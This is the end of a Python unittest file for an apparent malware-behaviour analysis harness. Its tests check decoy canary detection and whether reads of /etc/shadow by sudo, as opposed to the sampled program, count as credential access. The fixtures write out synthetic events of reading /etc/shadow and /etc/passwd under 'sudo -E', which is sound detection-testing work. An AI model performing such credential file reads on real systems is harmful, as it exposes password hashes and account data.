            (ev_dir / "done.json").write_text(json.dumps({"target": "chain_driver.py"}))
            (ev_dir / "decoy_after.json").write_text(json.dumps(
                {"decoy_total": 2, "canary_hits": [self.hit(self.FACT, "HERMES-CANARY-DISC-0001")]}))
            (ev_dir / "decoy_manifest.json").write_text(json.dumps({"files": [
                {"set": "discovery", "path": self.FACT, "canary": "HERMES-CANARY-DISC-0001"},
                {"set": "documents", "path": self.DOCS[0], "canary": "HERMES-CANARY-DOC-0001"}]}))
            rep = R.analyze_evidence(ev_dir, list(R.ALL_FAMILIES))
        leak = [f for f in rep["findings"] if f["rule_id"] == "decoy.canary_surfaced"][0]
        self.assertEqual(leak["set"], "discovery")
        out = P.evaluate(["discovery"], rep)
        self.assertEqual({c["id"]: c["status"] for c in out["checks"]}["planted_facts_collected"], P.OBSERVED)



class HelperActivityDoesNotSatisfyChecks(unittest.TestCase):
    """Found 2026-12-08 with chain_sudo: the `sudo -E` re-exec of a generated sample made sudo read /etc/shadow (PAM account
    check) and the rules blamed the sample, which satisfied credential_access.decoy_store_opened on its own."""

    def sudo_capture(self, root_python_reads=()):
        def e(line, name, pid, comm, ppid, ret=0, **args):
            return {"line": line, "name": name, "ts": line * 10, "pid": pid, "ppid": ppid, "comm": comm, "uid": 1000,
                    "ret": ret, "args": args}
        evs = [e(1, "sched_process_exec", 100, "python3", 99, pathname="/usr/bin/python3.12", argv=["python3", "d.py"]),
               e(2, "sched_process_exec", 107, "sudo", 100, pathname="/usr/bin/sudo", argv=["sudo", "-E", "python3", "t.py"]),
               e(3, "security_file_open", 107, "sudo", 100, pathname="/etc/shadow", flags=0),
               e(4, "security_file_open", 107, "sudo", 100, pathname="/etc/passwd", flags=0),
               e(5, "sched_process_exec", 109, "python3", 107, pathname="/usr/bin/python3.12", argv=["python3", "t.py"])]
        evs += [e(6 + i, "security_file_open", 109, "python3", 107, pathname=p, flags=0) for i, p in enumerate(root_python_reads)]
        return evs

    def status(self, report):
        out = P.evaluate(["credential_access"], report)
        return {c["id"]: c["status"] for c in out["checks"]}

    def test_sudos_own_shadow_read_is_not_the_samples_credential_access(self):
        rep = R.analyze_events(self.sudo_capture(), None, R.ALL_FAMILIES)
        self.assertEqual(self.status(rep)["decoy_store_opened"], P.NOT_OBSERVED)
        self.assertIn("file.sensitive_access.system_shadow", rep["helper_signals"])

    def test_the_root_process_sudo_started_reading_shadow_still_counts(self):
        rep = R.analyze_events(self.sudo_capture(["/etc/shadow"]), None, R.ALL_FAMILIES)
        self.assertEqual(self.status(rep)["decoy_store_opened"], P.OBSERVED)


if __name__ == "__main__":
    unittest.main()
